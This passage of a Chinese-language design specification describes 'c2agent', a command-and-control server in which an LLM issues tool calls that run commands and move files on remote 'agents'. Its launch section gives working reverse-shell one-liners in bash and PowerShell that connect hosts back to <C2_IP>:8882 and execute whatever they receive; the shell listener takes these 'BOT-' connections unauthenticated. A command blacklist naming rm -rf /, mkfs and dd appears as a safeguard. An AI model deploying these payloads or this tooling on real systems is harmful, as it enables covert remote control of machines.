        if engine.RequiresAuth(action) {
            sess.phase = PhaseAuthWait; broadcast(sess, auth_required)
            if !sess.awaitAuth() {                          // 会话级授权等待
                // 拒绝：该动作**绝不下发**受控端。回灌拒绝结果供模型参考，
                // 同批其余 tool_call 补 skip 结果以保持消息序列合法，并结束本轮。
                appendToolRaw(sess, tc.ID, "Error: user denied command execution (not executed)")
                addTranscript(sess, "system", "Denied: "+action+" (not executed)")
                for _, rest := range resp.ToolCalls[i+1:] {
                    appendToolRaw(sess, rest.ID, "Error: skipped because a previous command was denied")
                }
                denied = true; break
            }
            round = 0                                       // 授权通过 → 本会话轮数清零
        }

        // 封装 Job 入该 Agent 的线性队列（排队不超时），再等待本 Job 结果（执行中受超时）。
        job := &Job{Type: JobAction, SessionID: sess.ID, ToolCallID: tc.ID,
                    Action: action, Params: params, Result: make(chan JobResult, 1)}
        if err := agent.Enqueue(job); err != nil {          // Agent 已下线
            appendTool(sess, tc.ID, "Error: agent offline"); continue
        }
        res := <-job.Result                                 // ★无超时等待（超时在 dispatcher 内）
        appendTool(sess, tc.ID, resultString(res))
    }
    if denied { break }
}
```

关键点：
- **并发思考、串行执行**：多个会话的 LLM 调用可并发；所有实际下发受该 Agent 的
  队列约束，FIFO 串行，结果按 `SessionID` 精确回传来源会话。
- 每轮 assistant 消息必须**原样**回填（含 `tool_calls`），tool 结果以
  `{"role":"tool","tool_call_id":...,"content":...}` 追加到**本会话**历史。
- 网络错误（`NetworkError`）→ 仅终止**本会话**，追加 `[Network Error: ...]` 系统消息；
  是否移除整个 Agent 取决于超时策略（§9.4）。若 Agent 下线，其所有会话均收到网络错误。
- 业务错误（结果以 `Error:` 开头）→ 作为正常 tool 结果回灌，由模型决定后续策略。
- 用户拒绝 → 该动作**绝不下发**受控端；追加 `Error: user denied command execution (not executed)`
  的 tool 结果供模型参考，同批未处理的 tool_call 补 skip 结果，并**结束本轮**（拒绝即停止，
  不允许模型在同一轮内绕过）。
- 无论会话以**正常/停止/错误（LLM 或网络）**何种方式结束，都**统一发送一次 `done`** 终止事件；
  结束后会话回到 `idle` 且清除停止标志，可直接继续对话（无需 Reset）。

### 8.3 流式解析与 openai-go

LLM 调用统一使用官方库 **`github.com/openai/openai-go`**（含流式与 tools 支持）。
客户端初始化（兼容任意 OpenAI 兼容端点，如 Ollama / vLLM / DeepSeek）：

```go
import (
    "github.com/openai/openai-go"
    "github.com/openai/openai-go/option"
)

client := openai.NewClient(
    option.WithAPIKey(cfg.APIKey),
    option.WithBaseURL(cfg.APIBase),
)
stream := client.Chat.Completions.NewStreaming(ctx, openai.ChatCompletionNewParams{
    Model:       openai.ChatModel(cfg.Model),
    Messages:    msgs,   // []openai.ChatCompletionMessageParamUnion
    Tools:       tools,  // []openai.ChatCompletionToolParam（由动作表生成）
    Temperature: openai.Float(cfg.Temperature),
})
for stream.Next() {
    chunk := stream.Current()
    // chunk.Choices[0].Delta.Content        → 正文增量
    // chunk.Choices[0].Delta.ToolCalls[...] → tool_calls 增量（按 index 聚合）
}
if err := stream.Err(); err != nil { /* 网络 / 接口错误 */ }
```

- 逐 delta 累积：`delta.content` → 正文增量，广播事件；
  `delta.tool_calls[].index` → 按 index 聚合 `id` / `function.name` /
  `function.arguments` 片段，流结束后拼接为完整调用。
- 消息构造使用库辅助构造器：`openai.SystemMessage` / `openai.UserMessage` /
  `openai.AssistantMessage` / `openai.ToolMessage`；带 tool_calls 的 assistant 消息须
  **原样回填**（含 `tool_calls`）后再追加 tool 结果。
- 兼容不支持流式 tools 的端点：可选关闭流式（`stream=false`）后一次性解析（配置开关）。

> 上述类型名以所锁定的 openai-go 版本为准，go.mod 固定版本号。

---

## 9. 授权与轮数

### 9.1 授权模式（`auth_mode`）

| 值 | 名称 | 语义 |
| -- | ---- | ---- |
| 0 | N-Auto | 所有动作需授权 |
| 1 | H-Auto | 低风险自动，高风险需授权 |
| 2 | F-Auto | 全部自动 |

- 低风险：`get_cwd`、`list_dir`、`read_file`。
- 高风险：其余全部（含 `exec_cmd` 及各类写/删/改）。
- 非法值回退 `0`。
- 仅约束 **LLM 生成的动作**；Web 面板中操作员手动直连命令/文件操作不受约束。

### 9.2 轮数（`round_limit`）

- 每轮「LLM→动作→回灌」计数；自动执行累加，**授权通过时清零**（拒绝不清零），
  任何模式均生效。达到上限结束本轮，等待用户下一句。
- 与授权模式解耦。

### 9.3 交互

- CLI：`/y`、`/n`、`/auth [0|1|2]`（切换后即时重评估当前动作，不再需授权则放行）。
- Web：三段式滑动选择器；等待授权期间切换模式即时重评估。
- 授权等待是**会话级**：一个 Agent 的多个会话可同时等待授权，各自独立应答；
  CLI 只对当前活动会话显示，Web 按会话分别弹窗。
- 授权等待上限 **5 分钟**，超时视为拒绝（`awaitAuth` 在宣布请求前先登记决定通道，避免竞态丢单）。

### 9.4 执行超时与队列超时（`policy.timeout_action`）

| 阶段 | 是否受超时 | 说明 |
| ---- | ---------- | ---- |
| 排队等待（尚未出队） | **否** | Job 在队列中等待任意长时间均有效；仅受会话取消 / Agent 下线影响 |
| 执行中（dispatcher 已取出） | **是** | `context.WithTimeout(job.ctx, cmd_timeout)` 包裹 Backend 调用 |

> C2 的每次网络写另有 **10 秒写超时**，防止对端停止读取时 dispatcher 被阻塞而绕过上述超时。
>
> `Shutdown` 是例外：它是一次性本地操作，不等待远端响应；Native / Shell 都必须在有界时间内返回
> （10 秒写超时 + 1 秒宽限）。`waitJob` 只对“已开始的 shutdown”在 Agent 关闭后继续等待结果，
> 其余 Job 仍按 Agent 关闭处理；shutdown 的 nil 结果表示“已写入且本地流程完成”，不代表远端确认。

执行超时后的处理由 `policy.timeout_action` 决定：

- `"disconnect"`（默认）：认为受控端状态不可靠（可能被挂起命令占用读循环），
  关闭该 Agent 连接、令其**所有会话**与队列收到网络错误，等待受控端重连。
- `"fail"`：仅令**当前会话**该 Job 失败并继续队列；适用于可容忍后续命令
  排队等待的场景（存在后续 Job 连续超时的风险，需自行评估）。

> 长任务建议：让 LLM 用带重定向的独立运行方式（Linux `nohup cmd > log 2>&1 &` /
> Windows `start "" /b cmd > log 2>&1`）使 `exec_cmd` 立即返回，避免触发超时。

---

## 10. 多会话、指令队列与并发

### 10.1 三层并发模型

| 层级 | 并发粒度 | 规则 |
| ---- | -------- | ---- |
| 会话（Session） | 每会话一个 goroutine | 会话间完全独立，可并发调用 LLM、并发等待授权 |
| Agent 指令队列 | 每 Agent 一条 FIFO | 同一 Agent 的 Job **串行执行**，跨会话按入队顺序 |
| Agent 连接 | 每连接一把 `writeMu` | 保证心跳/响应/数据包字节级不交错 |

### 10.2 线性队列语义

- 每个 Agent 在注册时启动**唯一 dispatcher goroutine**，从 `jobs` channel 逐条取 Job 执行。
- 多会话产生的 Job 在同一队列中按**入队先后 FIFO**；不同 Agent 队列相互独立、完全并发。
- 队列元素携带 `SessionID` + `Result chan`，执行结果**只回传来源会话**，不串扰其他会话。
- 文件上传/下载、直连命令、关闭操作与动作指令**共用同一队列**，因此命令与传输永不交错。
- 队列容量为有界 channel；队满时入队阻塞（**仍不超时**），对会话形成背压。

### 10.3 超时与状态保护

- **排队等待不超时；执行中受 `cmd_timeout`**（详见 §9.4）。
- dispatcher 执行期间 `activeOps++`；Native 心跳 watchdog 跳过 `activeOps>0` 的 Agent（防误踢）。
- 会话停止/关闭：置 `job.cancelled`；未执行的 Job 直接跳过，执行中的按 Backend 能力取消或丢弃结果。

### 10.4 会话韧性

- 会话以**后台 goroutine** 运行，页面刷新/断连不中断；Web 重新订阅时先重放该会话状态快照
  （已生成正文 / 待授权动作 / 已执行结果），再接收实时事件（事件带 `agent` + `session` 字段过滤）。
- 关闭窗口不等于关闭会话；需显式 Stop 或 Close Session。

---

## 11. C2 模块设计（Go）

### 11.1 `internal/config`

- 结构：`Mode`、`LLM`、`Web`、`Native`、`Shell`、`FileServer`、`Transfer`、`Policy`。
- 默认配置文件为 `config.json`（控制端与受控端统一）；`mode` 取 `cli` / `web`（默认 `cli`，非法值回退 `cli`）。
- 加载 JSON；目录解析（`dl_temp_dir` 空 = `<cwd>/downloads`；`ul_temp_dir` 空 = 系统临时目录）。
- 校验：`auth_mode∈{0,1,2}`；Native `auth_token` 非空时才能启用；
  端口冲突检测；`cmd_timeout ≥ heartbeat_timeout`。

### 11.2 `internal/protocol`

- 常量、`EncodeHeader/DecodeHeader`、`EncodeTLV/DecodeTLV`、
  `EncodeRequest/EncodeResponse/EncodeDataPacket`、`PacketReader`（内部缓冲，处理半包/粘包）。
- 与 `remote/common/protocol.py` **逐字段对齐**。

### 11.3 `internal/crypto`

- 纯 Go ChaCha20（RFC 7539，32B key / 96b nonce / 32b counter），
  经 RFC 7539 §2.3.2 测试向量验证。
- `DeriveMaterial(token, nonce, dir)` 派生每连接的 key+nonce（公式见 §5.2）；
  跨 Go/C/Python 三端固定测试向量保证一致。
- `EncryptedConn`：包装 `net.Conn`，`Read` 解密、`Write` 加密，
  维护双向流计数（支持任意粘包/半包边界）。

### 11.4 `internal/command`

- LLM 可见动作表：`name → {cmdCode, params[], lowRisk, description, schema}`；
  仅给操作员/Web 使用的动作保留协议 code，但不在此表中，因此不会生成 LLM tools。
- `CheckSafety(action, params)`：对 `exec_cmd` 及 Shell 生成命令做黑名单/正则拦截
  （如 `rm -rf /`、`format c:`、`mkfs.`、`dd if=/dev/zero` 等）。
- `RequiresAuth(mode, action)`；`CodeFor` / `ParamsFor`（按固定顺序）。

### 11.5 `internal/agent/native`

- **server.go**：`net.Listen` → accept loop；每连接：
  1. 读 `register`（仅 nonce）→ 回 `register_response`；
  2. 建 ChaCha20 上下文 → 读 `register_confirm`（解密）→ 回 `register_ack`（加密，下发
     `heartbeat_interval_sec` / `cmd_timeout`）→ `Registry.Register`；
  3. 启动读循环，分发：心跳、disconnect、数据包路由、pending 响应。
  4. watchdog：`active_ops==0` 且心跳超时的 Agent 断开并移除。
- **backend.go**：`forward`（注册 future、写包、等响应、超时→NetworkError）；
  `SendControl`；`Upload`/`Download`（由队列串行调用，1024B 分包）。
- 用 channel 实现 `pending map[uint64]chan result`，读循环按 `request_id` 投递。

### 11.6 `internal/agent/shell`

- **server.go**：accept loop → 分配 `BOT-XXX` + marker → 启动读循环 →
  OS 探测 → hostname → `Registry.Register`。EOF 即移除。
- **backend.go**：`request(cmd)` 写 `cmd\necho <marker>\n`，等 marker 行，
  `stripShellResponse` 清理回显/提示符；线性调度（busy 则拒绝）。
  `edit_file` 用**哨兵包裹 + base64** 读取（`readFileWrappedCmd`/`extractWrappedEdit`），
  正文即使以 `Error:` 等开头也不会被误判为读取失败；文件超过可回写上限时明确拒绝。
- **shellcmd.go**：动作 → 单条 shell 命令（按 OS），含 `formatListing` 归一化，以及
  分段传输命令（`fileSizeCmd`/`readChunkCmd`/`truncateCreateCmd`/`appendBase64Cmd`）。
  读取统一限长：整文件读最多 `readFileByteCap` 字节（**所有平台**，避免大文件耗尽内存）；
  Windows 行范围读按字节偏移扫描并只读取选中区间（保留原始换行，最多 512 行）；`upload`/`download`
  由 C2 循环按偏移分段（见 §6.4），受控端只执行单条读/追加指令。

### 11.7 `internal/engine`

- `Engine` 持有 Registry、LLM client、config，并管理**多会话**：
  `sessions map[SessionID]*Session`、`agentIndex map[agentID]→sessions`、
  `activeSession map[agentID]SessionID`。
- `NewSession(agentID, title) *Session` / `CloseSession(id)` / `ListSessions(agentID)` /
  `SetActiveSession(agentID, id)` / `ResetConversation(sessionID)`。
- `BeginChat(sessionID, message)`：为**该会话**启动后台 goroutine（同一会话重复启动拒绝；
  同一 Agent 的不同会话可同时运行）。
- 会话事件经 **SSE** 推送：`GET /api/chat-stream?session_id=` 返回 `text/event-stream`，
  前端以 `EventSource` 订阅；"附加"模式先重放该会话快照，再接收实时增量。
- `Stop(sessionID)`、`SubmitAuth(sessionID, ok)`。
- `events.go`：订阅者集合 + 广播，事件带 `agent` + `session` 字段；客户端按字段过滤。

### 11.8 `internal/web`

- 标准库 `net/http`（Go 1.22 `ServeMux` 方法路由）+ `go:embed` 内嵌 `ui/`；**纯 Go、无 CGO**。
- 关键接口：
  - `GET /api/config`、`GET /api/agents`、`POST /api/agents/switch`
  - **会话**：`GET /api/sessions?agent_id=`、`POST /api/sessions/new`、
    `POST /api/sessions/close`、`POST /api/sessions/activate`、
    `GET /api/history?session_id=`
  - `POST /api/set-auth`、`POST /api/authorize-execute`（带 `session_id`）、
    `POST /api/stop`（带 `session_id`）、`POST /api/reset`（带 `session_id`）
  - `GET /api/chat-stream`（带 `session_id`；返回 SSE，附加时先重放快照）
  - `POST /api/exec-cmd`（直连命令，入 active Agent 的队列，不属任何会话）
  - `GET /api/files/cwd`、`GET /api/files/list`、
    `POST /api/files/{new,mkdir,rename,delete,copy,move}`
  - `GET /api/files/download`、`POST /api/files/upload`
- SSE 事件均携带 `agent` 与 `session` 字段，前端按当前会话过滤。
- 前端 `ui/`：左侧 Agent 列表、会话标签页（多会话切换/新建/关闭）、聊天区（Markdown / 终端风格）、
  授权弹窗、文件管理器、主题切换、授权模式滑动选择；**零构建**（原生 HTML/JS 控制台风格）。
- 上传：浏览器字节流式缓冲到 `ul_temp_dir`（uuid 唯一名）→ 传输 → 删除临时文件。
- 下载：两类受控端统一落到 `dl_temp_dir/<basename>`（重名覆盖）→ `http.ServeContent` 回传浏览器（临时文件保留）。
- 文件路径按 active Agent 的 OS 归一化（Windows 驱动器根处理）。

### 11.9 `internal/cli`

- 交互循环；命令：
  - `/agents`、`/target <id>`（切 Agent）
  - **`/sessions`、`/new [title]`、`/use <id|index>`（切会话）、`/close <id>`**
  - `/auth [0|1|2]`、`/reset`
  - `/upload <local> <dest>`、`/download <src>`、`/shutdown`、`/help`、`/quit`
- 当前上下文 = 活动 Agent + 活动会话；普通消息只进入活动会话。
- 授权提示 `/y` `/n` `/auth ...`；其他会话的授权在其被切为活动时提示。

### 11.10 `cmd/c2agent/main.go`

- 默认读取 `config.json`；解析 `--config`（覆盖默认路径）与 `--mode cli|web`（**优先级高于配置文件的 `mode`**）。
- 加载配置 → 建 Registry → 按配置启动 `NativeServer` 与 `ShellServer`（各自 goroutine）
  → 建 Engine（会话管理）。每个 Agent 注册时由 Registry 启动其 `runDispatcher`。
- `--mode cli`（或配置 `mode=cli`）：进入 `internal/cli` 循环。
- `--mode web`（或配置 `mode=web`）：启动 `internal/web` HTTP 服务（SSE + 内嵌 UI），浏览器访问。
- 优雅退出：取消 context、关闭监听、关闭所有连接与队列。

### 11.11 `internal/fileserver`

- 完全独立于 C2：仅当 `fileserver.enable=true` 时在独立 goroutine 中监听。
- 启动前校验端口范围、与 web/native/shell 的监听冲突、根目录存在且为目录；失败只记录日志并禁用该功能。
- `GET/HEAD /<path>`：目录返回 HTML 列表；普通文件用 `http.ServeContent` 返回（支持 Range/大文件）；不存在返回 404，非普通文件返回 403。
- 防穿越：拒绝 `..` 段与含 NUL 的路径，经 `filepath.EvalSymlinks` 解析后必须仍位于根目录内，否则返回 403。
- 资源限制：空闲连接超时 20s；同时处理请求数上限 20（目录条目数不限制）。
- 无鉴权：仅应部署在受信网络/VPN；默认监听 `0.0.0.0`，建议改为具体内网地址或 `127.0.0.1`。

---

## 12. 配置样例（`config.example.json`）

```json
{
  "mode": "cli",

  "llm": {
    "api_base": "http://localhost:11434/v1",
    "api_key": "deepseek",
    "model": "deepseek",
    "temperature": 0.7,
    "stream": true,
    "system_prompt": "You are an AI assistant that helps the user execute tasks.\nCURRENT OPERATING SYSTEM: {system_name}\n\nYou accomplish tasks exclusively through the provided tools. Rules:\n- Prefer absolute paths; the shell does not keep state between commands.\n- Read-only tools (get_cwd, list_dir, read_file) are safe; higher-risk tools may require user authorization.\n- For long-running tasks, start them detached (e.g. nohup ... & / start \"\" /b ...) so the tool returns promptly.\n"
  },

  "web": {
    "listen_host": "127.0.0.1",
    "listen_port": 8880
  },

  "native": {
    "enabled": true,
    "listen_host": "0.0.0.0",
    "listen_port": 8881,
    "auth_token": "change-me-shared-token",
    "heartbeat_timeout_sec": 60
  },

  "shell": {
    "enabled": true,
    "listen_host": "0.0.0.0",
    "listen_port": 8882,
    "bot_prefix": "BOT-"
  },

  "fileserver": {
    "enable": false,
    "listen_host": "0.0.0.0",
    "listen_port": 8883,
    "path": ""
  },

  "policy": {
    "auth_mode": 0,
    "round_limit": 20,
    "cmd_timeout": 60,
    "timeout_action": "disconnect",
    "max_sessions_per_agent": 8,
    "queue_capacity": 256
  },

  "transfer": {
    "dl_temp_dir": "",
    "ul_temp_dir": ""
  }
}
```

说明：
- `mode`：启动模式 `cli` / `web`（默认 `cli`）；命令行 `--mode` 优先级更高。
- `fileserver`：独立、无鉴权的静态文件服务器；`path` 空 = 程序同目录 `fileserver`（不存在则创建），显式路径必须存在且为目录；配置非法时仅记录错误并禁用该功能，不影响其他组件。
- `native` 与 `shell` 各自 `enabled` / 监听地址 / 端口，**相互独立**；可只启用其一。
- Native 必填 `auth_token`（与 `remote` 端 `--auth-token` 一致）；Shell 无鉴权。
- `native.heartbeat_timeout_sec` 同时作为下发给受控端的心跳基准：实际下发值为
  `heartbeat_interval_sec = ceil(2/3 × heartbeat_timeout_sec)`；它仍是 C2 watchdog 的超时判定值。
- `native.heartbeat_timeout_sec` 与 `policy.cmd_timeout` 的取值范围为 **1–600 秒**；ACK 下发值同样受该上限约束。
- `policy.auth_mode`：0=N-Auto / 1=H-Auto / 2=F-Auto。
- `policy.timeout_action`：执行超时后的处理，`disconnect`（默认，断开该 Agent）或
  `fail`（仅失败当前会话 Job，继续队列）。**排队等待始终不超时**。
- `policy.max_sessions_per_agent`：单 Agent 最大会话数；`policy.queue_capacity`：指令队列容量。
- `web.listen_host` / `listen_port`：Web 面板监听（默认 `127.0.0.1:8880`）；建议仅本机或 VPN。
- `transfer.dl_temp_dir` 空 = 程序工作目录 `downloads/`；`ul_temp_dir` 空 = 系统临时目录。

---

## 13. 启动与运行

```bash
# 本机构建
go build -o bin/c2agent ./cmd/c2agent

# 跨平台交叉编译（纯 Go / CGO_ENABLED=0）
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -o bin/c2agent_windows_amd64.exe ./cmd/c2agent
CGO_ENABLED=0 GOOS=linux   GOARCH=amd64 go build -o bin/c2agent_linux_amd64       ./cmd/c2agent
CGO_ENABLED=0 GOOS=darwin  GOARCH=arm64 go build -o bin/c2agent_darwin_arm64      ./cmd/c2agent

# 运行（默认读取 config.json；模式由配置 mode 决定）
./bin/c2agent --config config.json
# 命令行 --mode 覆盖配置文件中的 mode
./bin/c2agent --mode web --config config.json
```

**受控端 A（Native）**：

```bash
# Python 受控端（导入已按当前目录布局调整）
python remote/remote-py/main.py --c2-address <C2_IP>:8881 --agent-id server-01 --auth-token change-me-shared-token
# C 受控端（编译见 remote/remote-c/COMPILE.txt）
./c2agent_remote --c2-address <C2_IP>:8881 --agent-id server-01 --auth-token change-me-shared-token
# Go 受控端（remote/remote-go，独立 module）
./remote/remote-go/c2agent_remote --c2-address <C2_IP>:8881 --agent-id server-01 --auth-token change-me-shared-token
```

**受控端 B（Shell）**：

```bash
# Linux：反弹到 Shell 端口 8882
bash -c 'bash -i >& /dev/tcp/<C2_IP>/8882 0>&1'
# Windows PowerShell 一行式（把 <C2_IP> 换成 C2 地址）
powershell -NoProfile -Command "$c=New-Object Net.Sockets.TCPClient('<C2_IP>',8882);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=[Text.Encoding]::UTF8.GetString($b,0,$i);$o=iex $d 2>&1|Out-String;$sb=[Text.Encoding]::UTF8.GetBytes($o);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
```

启动后 Web 面板 / CLI 中同时可见 `server-01`（native）与 `BOT-001`（shell）。

---

## 14. 安全设计

| 风险 | 措施 |
| ---- | ---- |
| 任意客户端注册 Native | 挑战-响应：token 不明文；校验失败即断开、不注册 |
| Native 流量窃听 | 认证后 ChaCha20 全流量加密 |
| Shell Bot 无鉴权 | 明文；建议仅在内网/VPN 使用，或端口仅绑定内网 |
| 破坏性命令 | `CheckSafety` 黑名单/正则；`auth_mode` 分级授权 |
| Web 面板暴露 | 默认 `127.0.0.1`；公网需 SSH 隧道 / 反代 + 鉴权（v2） |
| 凭据泄露 | token 存配置文件（建议权限 600）；不写入日志 |
| 协议重放 | v1 静态 token；v2 可加 nonce+HMAC / TLS |

---

## 15. 错误处理

| 类别 | 判定 | 处理 |
| ---- | ---- | ---- |
| 成功 | 正常结果 | 作为 tool 结果回灌 LLM |
| 业务错误 | 结果以 `Error:` 开头 | 作为 tool 结果回灌，由 LLM 决策 |
| 网络错误 | 超时/断连/协议异常/未知 request_id | 抛 `NetworkError`；会话追加 `[Network Error]` 系统消息；按策略移除 Agent；事件推 error+done |
| 安全拦截 | `CheckSafety` 失败 | tool 结果 `Error: blocked by safety check` |
| 用户拒绝 | 授权被拒 | 动作**不下发**；tool 结果 `Error: user denied command execution (not executed)`，**结束本轮** |
| 解析失败 | tool arguments 非法 JSON | tool 结果返回解析错误提示，让模型纠正 |

> Shutdown 的成功（nil）仅表示关机请求已写入本地连接且本地 shutdown 流程完成；
> 受控端执行状态不可知，不表示远端已确认收到或执行。

---

## 16. 实施计划（里程碑）

| 阶段 | 内容 | 交付 |
| ---- | ---- | ---- |
| M1 | `config` + `protocol` + `crypto`（含 ChaCha20 测试向量） | 单元测试通过，与 remote-py 握手联调 |
| M2 | `agent` 抽象 + **线性指令队列/Job/dispatcher** + `native` server/backend | 能列出/读/写/执行，上传下载通过，watchdog 生效，超时语义正确 |
| M3 | `shell` server/backend + shellcmd | 反弹 shell 可探测、执行、文件管理 |
| M4 | `llm` client + tools + `engine`（**多会话 + 每 Agent 队列** + 授权/轮数/事件） | CLI 下多会话并发、双类 Agent 均可驱动，结果回传正确会话 |
| M5 | `web`（net/http + SSE + 会话管理 + 文件 API + `go:embed` 前端） | 浏览器全流程可用，刷新/重连不断会话，多会话独立 |
| M6 | `cli` 完善 + 构建脚本 + README + 联调回归 | 双模式产物，跨平台编译 |

---

## 17. 设计确认

| # | 审核点 | 确认结论 |
| - | ------ | -------- |
| 1 | 双受控端并存 | ✅ 受控端各自独立、**端口独立、参数由配置文件控制**（Native 8881 / Shell 8882，可分别启停） |
| 2 | Native 兼容性 | ✅ **完全逐字节兼容**，仅允许变量/参数级微调（如 `READ_FILE_LIMIT=51200`） |
| 3 | 加密算法 | ✅ **ChaCha20 自实现**（无三方依赖） |
| 4 | LLM 指令机制 | ✅ **原生 Tool / Function Calling** |
| 5 | 授权与轮数 | ✅ **三级 `auth_mode` + 授权通过重置轮数** |
| 6 | Shell Bot 鉴权 | ✅ **不鉴权**（连接即在线） |
| 7 | Web 框架 | ✅ **仅用标准库**（`net/http` + `go:embed`） |
| 8 | 前端形态 | ✅ **单页 `index.html`，原生 HTML/JS，零构建** |
| 9 | 项目 / module 命名 | ✅ **`c2agent`** |
| 10 | 配置结构 | ✅ **保持分区设计**（`llm/web/native/shell/policy/transfer`） |
| 11 | 多会话模型 | ✅ 每 Agent 多会话，独立历史/轮数/授权 |
| 12 | 队列超时语义 | ✅ 排队不超时；执行中 `cmd_timeout`；超时默认断开 Agent |
| 13 | 调度公平性 | ✅ 严格 FIFO（先入先执行） |
| 14 | 直连命令 / 文件操作 | ✅ 走同一 Agent 队列串行 |
| 15 | LLM 库 | ✅ `github.com/openai/openai-go` 官方库 |
| 16 | 交叉编译 | ✅ 全依赖纯 Go、`CGO_ENABLED=0` 交叉编译 |

---

## 18. 后续扩展（v2+）

1. TLS 叠加（Native）与 Shell Bot 连接口令。
2. `edit_file` 在 Native 端补全（当前已有 `0x08`）。
3. 断点续传 / 压缩传输。
4. Web 鉴权（Basic Auth / Token），用于公网部署。
5. 命令白名单 ACL（受控端侧二次校验）。
6. 审计日志 `audit.log`（动作/目标/结果哈希）。
7. 流式任务进度（长命令进度经 SSE 推送）。
8. 单一入口多协议自动分流（首包探测 Native vs Shell）。
9. 队列按会话公平轮转调度（可选加权/优先级）。
10. 会话持久化（历史落盘，重启恢复）。
11. 受控端单连接多通道并发（需改 remote 协议，突破单 Agent 线性执行瓶颈）。
```
